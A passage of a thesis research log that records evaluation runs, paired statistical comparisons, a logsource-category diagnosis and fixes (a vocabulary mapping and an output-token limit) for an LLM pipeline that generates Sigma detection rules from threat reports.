- `thesis/LITERATURE_NOTES.md` added (moved and updated; positioning marked as not current).
- The plan's definition of done now includes updating the chapter notes whenever a change
  or finding affects a thesis claim, so they cannot fall behind again.

Two things found while writing, recorded in the notes rather than hidden: the
Foundation-Sec probe ran from uncommitted scratch scripts (plan Inbox), and the
contamination definition was written during an exploratory measurement before being
formalised — unlike the defect-15 markers, it was not fixed in advance (CH7 item 31).

---

## 2026-09-24 — Baseline v2 (plan 1.5): the current pipeline, the first fully citable run

### What was run
- `eval/results/baseline60_v2.jsonl`, arm `baseline_v2`. The **same 60 cases** as baseline
  v1 (stratified sample, seed 0 — the set was checked to be identical before launch; rows
  are paired by `rule_id`). `qwen3-coder:30b` on every stage, all-local, web enrichment off,
  page and PoC GitHub inputs served from snapshots, contamination flags attached.
- Recipe as designed in Changes 19–21: `eval/preflight.py` passed all five checks (tunnel,
  model, context 262,144, 203 tests, 2-case smoke CITABLE; 4 min 37 s), then
  `eval/run_resilient.py -- --sample 60 --seed 0 --arm baseline_v2 --no-web-enrich`.
- **What differs from v1 (2026-09-19) — this is not a single-variable comparison:**
  pipeline Change 11 (`663f005`, validator guard) and Change 12 (`f9b64f1`, both stages read
  the whole source up to 100,000 characters); the PoC stage's GitHub inputs now come from
  the 2026-09-23 snapshots instead of live fetches; harness Changes 13–21 (recording, stop
  rule, gates — not meant to change pipeline behaviour); and run-to-run variation, since
  temperature 0 is not bit-for-bit repeatable on Ollama.

### Gates
**CITABLE** — all seven checks pass, 0 of 60 rows failing any of them. The first result
file with no caveat on its citability (v1: CITABLE WITH CAVEATS, 2).

### A network outage during the run, and what the guards did
- At case 52 of 60 (`a1507d71`, Securelist "Operation TunnelSnake") the connection to the
  Spark went silent while the analysis stage was waiting for an answer. The OpenAI client
  gave up (its defaults: 600 s per request, 2 retries); the pipeline carried on with an
  empty analysis ("0 indicators, 0 TTPs") and still generated 2 rules. **Change 16 refused
  that row** and stopped the run with status 2. Before Change 16 it would have been
  written and scored.
- Relaunch 1: the tunnel check passed, then the calls failed with connection errors →
  status 2 again. Relaunch 2: the tunnel did not answer for 5 rebuild attempts (~5 min).
  The VPN route to the Spark was unchanged throughout (GlobalProtect, `utun4`).
- Once the Spark answered again (~13:31 EDT), **the tunnel was rebuilt by hand**; the
  wrapper's next check found it and the run continued. Case 52 then passed in 166 s, so the
  failure was not specific to the case. The cause of the outage is unknown — reading the
  Spark's Ollama log needs admin rights.
- Checked afterwards: the wrapper's own rebuild call works when the network is up (the
  identical command on spare port 11435 returned in 0.7 s with a working tunnel). Its
  failures were the outage. Its success path is verified in isolation, not yet inside a run.
- Time: first row 14:25 UTC, last row 17:53 UTC; about 41 minutes of that was the outage
  and the two failed relaunches. Sum of per-case time: **169 min** (v1: 103 min).

### Results as the summariser prints them (unpaired means)

| Metric | v1 | v2 | Null baseline |
|---|---|---|---|
| S1 valid Sigma | 0.917 (n=60) | 0.950 (n=60) | — |
| S2 issues per rule | 1.00 (n=55) | 1.11 (n=57) | — |
| S3 logsource exact | 0.145 (n=55) | **0.123** (n=57) | 0.173 |
| S4 ATT&CK F1 | 0.123 (n=37) | 0.175 (n=40) | 0.092 |
| S5 detection-field F1 | 0.205 (n=53) | 0.239 (n=56) | 0.133 |
| Rules per case | 3.27 | 4.15 | — |
| Tokens per case | 37,126 | 53,803 | — |
| Seconds per case (mean / median) | 102.6 / 89 | 169.3 / 142 | — |

Clean cases only (55): S3 0.113, S4 0.189, S5 0.238. Flagged cases (5; 3–4 per metric):
too few for any conclusion.

### Paired comparison — the numbers to cite
Same cases; each metric only on cases scored in **both** runs. Exact McNemar for S1/S3;
paired bootstrap 95% CI of the mean difference (10,000 resamples, seed 0) for the rest.

| | n | v1 | v2 | Difference | Test |
|---|---|---|---|---|---|
| S1 valid | 60 | 55 | 57 | 3 only v1, 5 only v2 | p = 0.73 |
| S3 logsource exact | 52 | 8 | 5 | 5 only v1, 2 only v2 | p = 0.45 |
| S4 ATT&CK F1 | 35 | 0.119 | 0.133 | +0.014, CI [−0.048, +0.090] | 31 of 35 unchanged |
| S5 detection F1 | 51 | 0.200 | 0.203 | +0.003, CI [−0.074, +0.078] | 38 of 51 unchanged |
| Tokens per case | 60 | 37,126 | 53,803 | **+16,676 (+45%)**, CI [+11,705, +21,553] | higher in 50 of 60 |
| Seconds per case | 60 | 102.6 | 169.3 | **+66.7 (+65%)**, CI [+42.2, +99.0] | longer in 50 of 60 |
| Rules per case | 60 | 3.27 | 4.15 | +0.88, CI [+0.43, +1.38] | |

**The unpaired means mislead.** Unpaired, S4 rises 0.123 → 0.175; on the same cases it is
+0.014 with an interval that spans zero. The gap is composition: 5 cases are scored only in
v2 (their first rule parsed in v2, not in v1) and happen to score high (mean 0.467), 2 only
in v1 (mean 0.200). Same for S5 (+0.034 unpaired, +0.003 paired). Differences between runs
must be read paired; the summariser's own note says so.

### Reading
- **No change in rule quality is detectable at n = 60** from v1 to v2 on S1–S5. Change 12
  cut example copying into the attack vector (11 → 4, p = 0.039, measured on that stage
  alone), but that has not turned into measurably closer agreement with the human rules.
- **S3 is still at chance** (0.123, n = 57, against 0.173). Phase 2 is still needed, and v2
  is the reference it starts from.
- **The cost is measured and significant:** +45% tokens and +65% time per case.
- Not claimed: that the changes have *no* effect — 60 cases cannot detect small ones; the
  S4/S5 intervals still allow about ±0.08.

### Measured for the first time (earlier entries deferred these to baseline v2)
- **Defect 10 rate:** 186 of 417 generated rules (45%) had their `id` replaced by code
  (invalid or missing — the record does not separate the two), in 44 of 60 cases.
  Change 9 is doing a lot of work.
- **Regeneration:** 42 of 60 cases needed a second generation call (review errors or
  coverage gaps); 102 generation calls in total.
- **Example copying persists in the full run:** case 52 (a Windows kernel rootkit report)
  got the attack vector "memory_corruption via http, entry point /saml/login", which is the
  prompt's Example A. Not counted systematically here; the probe's markers can be run over
  v2's recorded attack vectors (plan 2.1).

### Limitations to disclose
- v1 → v2 bundles several changes (above); a difference could not be attributed to one of
  them, and none was found.
- The paired tests were computed with a scratch script using scipy/numpy, which are
  installed in the environment but not declared. Before any of these p-values is cited, a
  committed script must reproduce them (proposed next: `eval/compare_runs.py`, standard
  library only, tests first).
- One manual intervention during the run (the tunnel rebuild).

### Status
Plan 1.5 done; **Phase 1 complete**. `baseline60_v2.jsonl` replaces v1 as the reference.
Next in the plan: 2.1, the logsource diagnosis (offline, from v2's recorded suggestions).

---

## 2026-09-24 — Plan 2.1: where the log source goes wrong (diagnosis, offline)

### Question
S3 (logsource exact match) is at chance: 0.123 on baseline v2 against a null baseline
of 0.173. The plan asked where it goes wrong — the analysis stage's suggestion, the
attack-vector stage's telemetry, or the rule ignoring a correct suggestion (defect 11).

### Method
`eval/diagnose_logsource.py` (21 offline tests, `tests/test_diagnose_logsource.py`,
written first; full suite 224 passed), run on `eval/results/baseline60_v2.jsonl`. No
LLM, no network. Every number below is printed by that script.
- **First, which field fails.** S3 needs category, product and service to agree. In v2's
  57 scored cases the rule's category matches gold in 16, the product in 26, and a wrong
  `service` alone explains only 1 case (v1: 0). So the category is compared.
- **Definitions fixed before any bucket count was computed** (script docstring and
  tests): rule and gold category read from the row's S3 score, same normalisation as the
  scorer; top suggestion = first of the analysis stage's `logsource_suggestions`;
  offered = the first three (all the generation prompt shows). Each case falls in exactly
  one bucket.

### Result — pre-registered buckets (n = 57)

| Bucket | Cases | Meaning |
|---|---|---|
| right_suggested | 15 | analysis top suggestion right, rule right |
| right_rescued | 1 | suggestion wrong, rule right |
| **overridden** | **14** | **suggestion right, rule wrong — defect 11** |
| ranked_low | 7 | gold offered as suggestion 2 or 3, rule wrong |
| followed_wrong | 11 | gold not offered, rule = the wrong top suggestion (4 have no gold category) |
| wrong_elsewhere | 9 | gold not offered, rule differs from the suggestion |

- **The analysis stage's top suggestion has the right category in 29 of 57 cases**
  (51%); the gold category is among the three offered in 36.
- **The generation stage keeps a correct top suggestion in 15 of 29 and overrides it in
  14.** It rescues a wrong one once. Defect 11 is now measured: about half of the
  correct suggestions are lost at generation.
- The gold category appears in **some** rule of the response in 29 of 57 cases, in the
  first rule (what S3 scores) in 16.
- Web labels when the gold rule is not a web rule (46 cases): attack-vector telemetry web
  in 16, analysis top suggestion web in 4. The pre-registered rule-side measure (category
  `webserver` or `proxy`) gives 3 — **an undercount**: it does not recognise
  `webserver_access_log`, which is not a Sigma category (see below). Counting it from the
  script's confusion list, the rule names web telemetry in 16 of the 46, the same as the
  attack-vector stage.

### Result — post-hoc measures (added after the first run; not pre-registered)
Found by reading the confusion list, then added to the same committed script with their
own tests, labelled post-hoc in its output.
- **The rule's category is the attack-vector stage's telemetry label, verbatim, in 24 of
  the 41 wrong rules** — and in 10 of the 14 overridden cases.
- **17 of the 41 wrong rules use a category that no rule in the local SigmaHQ corpus
  uses** (37 categories there): `webserver_access_log` 15, `web_proxy` 1,
  `email_gateway` 1. These are labels from the attack-vector stage's own 13-value
  vocabulary, which is not Sigma's. Such a rule can never match.
- **Had the rule used the analysis stage's top suggestion verbatim, S3 would be 0 of
  57.** The suggestion's `service` is `sysmon` in 44 cases (and `webserver_access_log` in
  8), while SigmaHQ's Sysmon-based rules carry only category and product. So "make the
  rule follow the suggestion" (plan 2.2 as worded) would fail as it stands.

### Mechanism (inspected in the prompts, not measured)
- **The generation prompt ranks the attack vector above the analysis stage.** Its rule 2:
  "At least one rule MUST target the PRIMARY ATTACK VECTOR … the logsource of that rule
  must match the telemetry where that traffic is observed. Initial-access detection is
  MANDATORY when an exploit is described." The attack-vector summary near the top of the
  prompt includes "Primary telemetry: <label>"; the analysis suggestions are appended to
  the Sysmon reference block (`stage_generate.py:273`).
- **Two vocabularies.** The attack-vector stage chooses from 13 labels of its own
  (`webserver_access_log`, `web_proxy`, `network_ids`, `email_gateway`, …), not Sigma
  categories; the generation stage copies them into `logsource.category`.
- **The analysis prompt's only example** suggests `category: process_access`,
  `product: windows`, `service: sysmon` — the likely source of the 44 `sysmon` services
  (the same pattern as defect 15: a worked example copied).
- Plausible, not shown: "initial access is mandatory" also pushes the initial-access rule
  first, while many gold rules detect post-exploitation on the host — consistent with the
  gold category appearing in a later rule more often than in the first.

### What this means for the order of 2.2–2.4 (a proposal; the user decides)
1. **One vocabulary** — the attack-vector stage's telemetry must be expressed in Sigma
   categories before it reaches generation (17 unmatchable categories). New task.
2. **The suggestion's service** — the analysis example teaches `service: sysmon`; fix it
   before the suggestion can be used as a constraint (0 of 57 otherwise).
3. **2.2, precedence** — make the (corrected) suggestion the instruction for the rule's
   logsource, and resolve the conflict with generation rule 2 (14 overridden, 10 of them
   by the attack-vector label).
4. **2.3, web bias** — still 16 of 46 non-web cases labelled web by the attack-vector stage.
5. **2.4, boilerplate** — not indicated: the analysis stage gets the category right in
   about half the cases with the whole page; nothing here points to boilerplate.
Ceiling to keep in mind: had the rule always taken the top suggestion's *category*, the
category would be right in 29 of 57, not 16 — a bound on what the generation-side fixes
(1–3) can reach on category alone; exact match also needs product and service.

### Limitations to disclose
- Category only; product is a second failure (the top suggestion's category and product
  both agree with gold in only 18 of 57) and is not diagnosed here.
- The post-hoc measures were chosen after seeing the data; they describe this run and
  motivate changes, they are not a test of a hypothesis.
- One run, n = 57; the buckets are counts, with no inference attached.
- "Used by no SigmaHQ rule" is judged against the local corpus copy (`data/sigma`), not
  the full Sigma taxonomy specification.

### Status
Plan 2.1 done. The next change waits for the user's choice of order.

---

## 2026-09-24 — Change 22 (plan 2.2a): the attack-vector telemetry reaches later stages in Sigma's vocabulary

### Motivation (plan 2.1)
The attack-vector stage chooses `primary_telemetry` from 13 labels of its own. The
analysis and generation stages read it through `format_vector_summary` and copied it:
in baseline v2 the rule's category was the label verbatim in 24 of 41 wrong rules, and
17 of 41 used a category no SigmaHQ rule uses (`webserver_access_log` 15). The analysis
stage also put the label in its suggestion's `service` (8 cases).

### Design decisions
| Decision | Why |
|---|---|
| Translate in the summary the later stages read, not in the attack-vector prompt | The stage's *choices* stay the same (the web bias is step d, measured separately); only the words change. One variable. |
| 7 labels map to a Sigma category: `webserver_access_log`→`webserver`, `web_proxy`→`proxy`, `firewall`, `dns`, `process_creation`, `file_event`, `registry_event` | Each target is used by SigmaHQ rules (checked against the local corpus, pinned by a test). `dns` → `dns` (network DNS logs), not `dns_query` (Windows Sysmon): the stage's list is network-oriented. |
| 6 labels have no single Sigma category (`waf`, `network_ids`, `cloud_audit`, `email_gateway`, `auth_log`, `other`) → described in plain words, "(no single Sigma logsource category)" | Such logsources are defined by product/service or do not exist; no snake_case text is left to copy. Sigma's `authentication` category appears only in one deprecated rule, so `auth_log` is not mapped to it. |
| The raw label is kept in `context["attack_vector"]` and in evaluation rows | Plan 2.1's diagnosis reads it; the record should say what the stage chose. |
| The taxonomy retrieval query still uses the raw label | Keeps retrieval unchanged, so the measurement isolates what the model reads. |

### Verification (offline)
Tests written first, seen failing: **18 tests** (`tests/test_telemetry_vocabulary.py`)
— the table covers exactly the 13 labels the prompt offers (parsed from the prompt); each
mapped label is shown as its Sigma category and its own text disappears; unmapped labels
are described in words with no backtick or underscore; an unknown label is shown in
words; a missing one as "unknown"; the stored attack vector is unchanged; mapped
categories are used by SigmaHQ rules (skipped without `data/sigma`). Full suite **242
passed**.

### Measurement plan (fixed before the run)
Same 60 cases, recipe as baseline v2, arm `p2a_vocabulary`, file
`eval/results/p2a_vocabulary60.jsonl`; compared paired with baseline v2.
- Primary: first rules whose category no SigmaHQ rule uses (v2: 17 of 57 scored).
- Secondary: S3 (and S1, S4, S5) paired; the 2.1 buckets rerun with
  `eval/diagnose_logsource.py`.
- Not predicted: the effect on S3. Most of the 17 had a non-web gold rule, so a real
  category name can still be the wrong one; this change removes an impossibility, it
  does not choose better.

### Status
Code and tests done; the measurement run follows.

---

## 2026-09-24 — Change 23: a committed paired-comparison script (`eval/compare_runs.py`)

### Motivation
The baseline v1 → v2 paired tests came from a scratch script using scipy/numpy, which
the project does not declare; the log said they were not citable until a committed
script reproduced them. With one run per Phase 2 change (user decision), every change
needs this comparison.

### Design
Standard library only (`math.comb`, `random`). Cases matched by `rule_id`; each metric
on the cases scored in both runs. S1/S3: exact McNemar (two-sided binomial on the
discordant cases, capped at 1). S4, S5, tokens, seconds, rules: mean difference with a
paired bootstrap 95% interval (10,000 resamples, seed 0, percentile with linear
interpolation as numpy's default). Reports cases present in only one file.

### Verification
Tests first, seen failing: **11 tests** (`tests/test_compare_runs.py`) — McNemar against
hand-computed values, including 8 vs 1 → p = 0.0390625, the logged Change 12 result;
linear-interpolation percentiles; a reproducible bootstrap; only cases scored in both
runs are paired; and a regression test that reproduces the baseline v1 → v2 comparison
from the committed result files. Full suite **253 passed**.

Reproduction: every count, mean, difference and p-value logged for v1 → v2 is
reproduced exactly. The intervals differ in the last digits (another random generator);
**cite these, from the committed script**:

| | Scratch (logged) | Committed |
|---|---|---|
| S4 difference, 95% CI | [−0.048, +0.090] | **[−0.048, +0.086]** |
| S5 difference, 95% CI | [−0.074, +0.078] | **[−0.072, +0.075]** |
| Tokens per case | [+11,705, +21,553] | **[+11,752, +21,451]** |
| Seconds per case | [+42.2, +99.0] | **[+42.0, +98.9]** |
| Rules per case | [+0.43, +1.38] | **[+0.42, +1.38]** |

No conclusion changes. The limitation logged with baseline v2 (paired tests from a
scratch script) is resolved.

---

## 2026-09-24 — Correction: the baseline v2 interruption was two separate events

The baseline v2 entry (above) described one network outage and said the VPN route "was
unchanged throughout". Both are wrong. The user reported reconnecting the VPN, and the
GlobalProtect client logs (read-only, on this laptop) show what happened:

```
10:11:55  IPSec tunnel creation finished with Gateway vpn.usf.edu.
13:24:48  (no answer from the gateway from here on — "tunnel downtime 54117 ms")
13:25:42  Tunnel is down due to keep-alive timeout.
          ("Too many outstanding keepalive and no response from GP gateway")
13:26:10  Select a gateway that you want to manually connect.   (auto-restore stops here)
13:31:10  IPSec tunnel creation finished with Gateway vpn.usf.edu.   (the user reconnected)
```

The reconnect gave back the same interface (`utun4`) and address, which is why the
route check during the run did not show it.

**Event 1 — one LLM call hung (cause unknown).** Case 52's first analysis call never
answered and ended in a client timeout (600 s per attempt, 2 retries). The network was
up: the case's other calls, made *after* that timeout, succeeded (the stop message counts
1 failed call of 4), and the VPN did not fail until 13:24:48. On the rerun the case passed
in 166 s. Hypothesis, not shown: a generation that did not stop — the Ollama client sets no
output limit (`max_tokens`), so a repetition loop runs until the timeout. The Spark's
Ollama log needs admin rights to check.

**Event 2 — the VPN dropped** (13:24:48–13:31:10): the USF gateway stopped answering the
tunnel's keep-alives. Not a session time limit — no logout or lifetime message, and 3 h 13
min after connecting is not a round number — but this is one event. The client's automatic
restore ends at "select a gateway … manually", so **a drop needs the user to reconnect**;
the relaunch wrapper gives up after ~12 minutes.

Unchanged: the stop rule refused the affected rows both times, and the file is CITABLE.
Corrected in CH5 §5.6 and CH7 item 33. Two findings go to the plan's Inbox (an output cap
for LLM calls; how long the wrapper should wait for a manual VPN reconnect).

---

## 2026-09-24 — The Change 22 run paused at 33 of 60: the Spark's Ollama is shared

At case 34 (`research.checkpoint.com` "Stealth Falcon", CVE-2025-33053) the analysis call
waited more than 40 minutes with the VPN and tunnel working. Read-only checks on the
Spark at 17:23 showed:
- another account (`kbanstola`, 2 sessions) running a project (`SOC_Companion`) whose
  processes use the GPU;
- **four clients connected to the same Ollama server** (`127.0.0.1:11434`), one of them
  our SSH tunnel;
- Ollama showing our model as "Stopping…" (unloading, as when another request needs a
  different model or setting), GPU at 92–94%.

So requests from another user's application compete with ours for one model server.
This is the likeliest explanation of the hung call here and of the one in baseline v2
(case 52) — **not shown**: Ollama's own log needs admin rights.

Checked, read-only, whether contention could have silently cut prompts (a model reloaded
with a smaller context would truncate without an error): in every recorded call of
baseline v2 (323) and of this run (177), characters per prompt token stay between 3.8 and
4.9, no prompt stops at a round limit, and the largest is ~22k tokens of a 262,144 window.
**No sign of truncation.**

Decision (user): stop the run and resume when the Spark is quieter. Stopped at 17:26; the
file holds 33 complete rows (the refused case 34 was never written). The resume will
continue at case 34 **on the same code (`48f022e`)** — no pipeline change lands until this
run is complete.

### Limitations to disclose
- The Spark is shared: time per case (C2) partly measures other users' load, and runs
  can stall while others use the server. Token counts are unaffected.
- A run interrupted and resumed spans two periods; the per-case results do not depend on
  it (each case runs whole on one code version), the timing might.

---

## 2026-09-24 — Defect 19: an unbounded generation loops and never finishes (correcting the "shared Spark" explanation)

### What happened
The Change 22 run was resumed at 18:12 with the Spark idle (GPU 0%, no model loaded, the
other user's clients idle). Case 34 (`9a2d8b3e`, Check Point "Stealth Falcon") stalled
again in the same analysis call: 3 attempts × 600 s, then the stop rule; the wrapper
relaunched and it stalled a third time. The run was stopped at 18:48 (33 rows, intact).

### Diagnosis (a scratch probe — a diagnostic, not a measurement)
The case was run through the real pipeline (same code, same snapshots), and the analysis
stage's LLM request was sent **streamed, with an output cap of 30,000 tokens**, to see
whether tokens flow or never arrive:
- first token after **5.3 s** — the request was not queued behind anyone;
- tokens flowed at ~40/s and never stopped: **116,776 characters in 722 s**, ended by the
  cap (`finish_reason = length`), JSON never closed;
- the output lists 13 real ATT&CK techniques, then **336 invented sub-techniques in
  sequence: `T1562.001`, `.004`, `.006` … `T1562.339`** (the real T1562 has about a dozen).
  88% of the output is the loop.

In baseline v2 the same call ended normally (4,637 tokens, 92 s). Under Change 22's
slightly different prompt the model falls into the loop on every attempt (at least five,
across two runs, and the probe) — at temperature 0 a retry repeats it.

### Mechanism
No LLM call sets an output limit (`OllamaLLMClient.generate` passes no `max_tokens`), and
the analysis prompt asks for a list of technique mappings with no maximum length. A loop
therefore runs until the client timeout (600 s) on each of its 3 attempts. The stop rule
(Change 16) treats the timeout as an infrastructure failure, so the run halts at the same
case every time — the risk recorded as CH7 item 28, now observed.

### Corrections to earlier entries
- "The Change 22 run paused at 33 of 60: the Spark's Ollama is shared" named contention as
  the likeliest cause of the case-34 stall. **Wrong for case 34**: it is this loop. The
  shared server remains a fact and a timing limitation (CH7 item 37).
- Likely, not shown: the hung analysis call of baseline v2's case 52, and the two analysis
  calls that took ~690 s but produced only ~4,200 tokens (`b7155193` in v2, `ad7085ac` in
  this run — a first attempt timing out, then a normal retry) were the same kind of loop.

### What the product does today
In the web app a user would wait ~30 minutes, and the pipeline would then continue on an
empty analysis and still show rules — the defect-12 pattern, in production.

### Status
Open. A fix is a pipeline change (it breaks the Change 22 code freeze), so it waits for the
user's decision. The probe is a scratch script; if its numbers are cited, a committed
version must reproduce them.

---

## 2026-09-24 — Change 22's stopped run: what the 33 finished cases show (interim, descriptive)

`eval/results/p2a_vocabulary60.jsonl` (33 rows, stopped by defect 19; committed as
evidence). All seven gates pass on its rows. Compared with baseline v2's rows for the
same 33 cases, using only committed scripts (`compare_runs.py`, `diagnose_logsource.py`
on the v2 subset). **Interim and descriptive:** 33 of 60 cases, no test is claimed; the
pre-registered measurement is the full rerun (with Change 24), which supersedes these rows.

| | v2, same cases | Change 22 |
|---|---|---|
| Wrong rules whose category no SigmaHQ rule uses (pre-registered primary) | 12 | **1** (`security`) |
| Rule category right | 4 / 32 | 7 / 31 |
| Correct top suggestion overridden | 10 | 4 |
| Rule category = the attack-vector label verbatim | 16 | 5 |
| Rule on web telemetry (`webserver`/`proxy`) when gold is not web | 2 | 9 |
| S3 exact, paired | 2 / 30 | 4 / 30 (2 gained, 0 lost; p = 0.50) |
| S4, S5, tokens, seconds (paired) | — | differences within noise |

Reading:
- The change does what it was built for: impossible categories nearly vanish (12 → 1).
- Part of them become right; part become a real but wrong category — `webserver_access_log`
  is now `webserver` on host rules. The attack-vector stage's web bias is unchanged (web
  telemetry on 9 non-web cases in both runs); it now reaches the rule under a valid name.
  That is step (d).
- The analysis stage copies the new wording too: its top suggestion's `service` is
  `webserver` in 4 cases (was `webserver_access_log`). Step (b).
- S3 barely moves: product and service are still wrong in most cases.
- The partial file's unpaired means (S4 0.068, S5 0.156) are far below v2's full-run means
  only because these 33 cases are harder — v2 scores 0.127 and 0.136 on the same cases.
  Another instance of why runs are compared paired.

---

## 2026-09-24 — Change 24 (defect 19): every LLM answer has a bounded length; a cut answer is the model's failure

### Motivation
Defect 19: an answer that loops never finishes. With no output limit, each attempt ran to
the 600 s client timeout; the stop rule (Change 16) read the timeout as an infrastructure
failure and halted the run at the same case every time. In the web app the user would wait
~30 minutes and then get rules built on an empty analysis.

### Design decisions
| Decision | Why |
|---|---|
| Every Ollama call asks for at most **16,384** output tokens (`OUTPUT_TOKEN_LIMIT`) | Above every answer that finished in baseline v2 (longest 12,374 tokens, pinned by a test), so it binds only on answers that would not have finished. At ~40 tokens/s a looping attempt now ends in ~7 min instead of 10. |
| A cut answer (`finish_reason = "length"`) is retried up to **2** times | The same number of attempts the OpenAI client gives a timeout today; two of the ~690 s analysis calls in the logs show a retry can escape a loop. |
| If every attempt is cut → `OutputLimitReached`, an ordinary exception | The stage handles it as it handles any error today: it uses its empty default. No new behaviour in the stages. |
| A cut attempt is recorded with `output_limited = True` and `ok = True` | The call worked; the model did not finish. **The stop rule stays for infrastructure failures** (connection, timeout, server errors). A model failure is a result of the pipeline and is measured with the case — the case is written and scored as what the pipeline produced. |
| The summariser prints "answers cut at limit: N calls in K cases" | Visible in every report; not a citability gate, because it is a finding, not a measurement fault. |
| Not changed: the analysis prompt's unbounded technique list; invented technique IDs | Both change finished answers too, so each gets its own measured step (plan, below). |

### Verification
Tests first, seen failing: **10 tests** (`tests/test_output_limit.py`) — every call asks for
the limit; a finished answer returns after one call; a response without `finish_reason`
counts as finished; a cut answer is retried and a finished retry is used; cut on every
attempt → `OutputLimitReached` after 3 attempts, each recorded `output_limited`, none as
failed; the error is an ordinary `Exception`; telemetry counts cut calls; a cut answer does
not trigger the stop rule; the summariser reports it and the verdict stays CITABLE; the
limit exceeds the longest finished answer in the committed baseline v2 rows. Full suite
**263 passed**.

Live, on the Spark: a non-streamed call with `max_tokens = 5` returned `finish_reason =
"length"`, 5 completion tokens — Ollama's OpenAI endpoint honours the limit and reports it.

### Limitations to disclose
- The limit's value rests on one reference run's longest answer (12,374 tokens).
- At temperature 0 a retry may repeat a loop (case `9a2d8b3e` did, every time): the limit
  bounds the time, it does not prevent the loop.
- Under heavy load on the shared Spark, 16,384 tokens could take longer than the 600 s
  timeout; that attempt would then count as a timeout (infrastructure) again.

### Next
The Change 22 measurement restarts from scratch on Changes 22 + 24:
`eval/results/p2a_vocabulary60_r2.jsonl`, arm `p2a_vocabulary_r2`. Measurement plan as fixed
for Change 22 (primary: first rules whose category no SigmaHQ rule uses, v2 17/57;
secondary: S3 paired, the 2.1 buckets), plus the count of answers cut at the limit.

---

## 2026-09-24 — Change 22 measured (plan 2.2a, run on Changes 22 + 24)

`eval/results/p2a_vocabulary60_r2.jsonl`, arm `p2a_vocabulary_r2`, code `07cb664`, the same
60 cases, started 19:51, 166.8 min, no relaunch, no manual step. **CITABLE** (all seven
gates). Answers cut at the output limit: **2 calls in 2 cases**, both rescued by the retry —
`9a2d8b3e` (the case that stopped the first run: first attempt cut at 16,384 tokens after
349 s, retry finished at 5,188 tokens) and `a1507d71` (**baseline v2's case 52**, whose hang
was unexplained — the same kind of loop). The loop is not deterministic after all: it hit
case `9a2d8b3e` on five attempts earlier in the day, once here.

### Pre-registered measures (plan fixed in the Change 22 entry), against baseline v2
Committed scripts: `compare_runs.py baseline60_v2.jsonl p2a_vocabulary60_r2.jsonl` and
`diagnose_logsource.py` on each file.

| Measure | v2 | Change 22 | Note |
|---|---|---|---|
| **Primary: wrong rules whose category no SigmaHQ rule uses** | **17** of 57 scored | **1** of 53 (`security`) | the change's purpose |
| S3 logsource exact, paired (n = 52) | 6 | **11** | 5 gained, 0 lost; exact McNemar **p = 0.062** |
| S1 valid first rule, paired (n = 60) | 57 | 53 | 5 lost, 1 gained; p = 0.22 (below) |
| S4 ATT&CK F1, paired (n = 35) | 0.171 | 0.190 | +0.019, 95% CI [−0.019, +0.067] |
| S5 detection F1, paired (n = 51) | 0.213 | 0.243 | +0.030, 95% CI [−0.023, +0.090] |
| Rules per case | 4.15 | 3.67 | −0.48, CI [−0.98, −0.05] |
| Tokens / seconds per case | — | — | no difference (CIs span zero) |

2.1 buckets (category level): **overridden 14 → 3** (defect 11: generation now keeps the
analysis stage's category far more often); right_suggested 15 → 18; ranked_low 7 → 12;
followed_wrong 11 → 14; wrong_elsewhere 9 → 6. Rule category right 16/57 → 18/53.

### Where the web bias went (non-web gold cases: v2 46, now 46)
Attack-vector telemetry web 16 → 18 (the stage was not changed); **analysis top suggestion
web 4 → 11**; generated rule web (`webserver`/`proxy`) 3 → 18. In v2 most web-biased rules
carried the non-Sigma label, so they did not count as web; now the label reads "Sigma
logsource category `webserver`", and the analysis stage follows it. **The web bias now
flows through legitimately named categories** — step (d) is where it has to be fixed.
The analysis suggestion copies the new wording as its `service` (`webserver` 10 times;
was `webserver_access_log` 8) — step (b).

### The S1 drop (5 lost first rules), inspected
None involves a cut answer. 3 are malformed YAML in the first rule (e.g. an unquoted value
containing `Content-Disposition: form-data; …`); 2 are the generation stage's JSON failing
to parse ("Invalid control character", "Invalid \escape") → no rules at all — the known
risk of `json_mode` on generation (defect 5). Consistent with run-to-run variation at
p = 0.22; recorded because S2–S5 are computed only on rules that parse.

### Reading
- Change 22 did what it was designed for: impossible categories 17 → 1, and generation
  overrides a correct suggestion far less (14 → 3).
- S3 moved in one direction only (6 → 11 on the same cases, no case lost), p = 0.062 — not
  significant at 0.05 with n = 52. Unpaired, S3 is 0.208 (11/53) against a chance level of
  0.173 (≈ 9 of 53 expected): above chance for the first time, not distinguishably so.
- What still limits S3: the web bias (now visible), the suggestion's service, and product.
  Steps (b) and (d) target exactly these.

### Limitations to disclose
- The run is on Changes 22 + 24. Change 24 changed nothing in 58 cases (no cut answer) and
  rescued 2; it is not a confound for the categories.
- The primary measure's counts are not tested paired here (`compare_runs.py` does not
  compute it); 17 → 1 is reported as counts.
- p = 0.062 must not be written as a significant improvement.

### Status
Plan 2.2a done. Reference for the next step: this file. Next: 2.2b, the analysis
suggestion's `service`.

---

## 2026-09-25 — Change 25 (plan 2.2b): a suggested log source with a category carries no service

### Motivation
The analysis stage's top suggestion carried a service in every case — `sysmon` 35 of 53 and
`webserver` 10 after Change 22 — and it matched the human rule's service in **0 of 53**
(`diagnose_logsource.py`, the measure added below). Source: the COMBINED_ANALYSIS prompt's
reference table ("windows/sysmon", "linux-windows/apache-iis") and its only example
(`"service": "sysmon"`). Consequence for plan step (c): a rule that followed the suggestion
verbatim would score 0 of 53 on S3.

### What SigmaHQ does (measured on the local corpus, 3,691 rules)
| Rules | Count | Carry a service |
|---|---|---|
| with a category | 2,880 | **12** |
| without a category | 811 | **792** (`windows`/`security` 168, `windows`/`system` 74, `aws`/`cloudtrail` 56, `linux`/`auditd` 53, …) |
1,593 `process_creation` rules, none with a service; 82 `webserver` and 55 `proxy` rules,
none with a product or service. `service: sysmon` appears in 4 rules, all without a
category. In the 60-case sample, 52 gold rules have a category and no service; 5 have no
category and a service (`security` 3, `http` 1, `sslvpnd` 1).

### Design (the user's decision: "use service only when it doesn't have a category")
| Decision | Why |
|---|---|
| A suggestion with a category → service removed, old value kept in `service_dropped` | Sigma's convention (12 exceptions in 2,880); the record lets the future assistant explain what it removed |
| No category → the service stays | There it *is* the log source (792 of 811) |
| No category and a (product, service) pair no SigmaHQ rule uses → `service_to_confirm` | User: when unsure, ask the analyst. Recorded only; shown to the analyst in Phase 3, **not** to the rule writer, so it cannot change the rules |
| Known pairs from `data/sigma/rules` (73 pairs, committed as `backend/pipeline/sigma_known_services.json`, rebuilt by `scripts/build_sigma_known_services.py`) | The directory the retrieval index uses; `rules-emerging-threats` (the scored answers) is excluded — 8 pairs appear only there, e.g. `fortios`/`sslvpnd` |
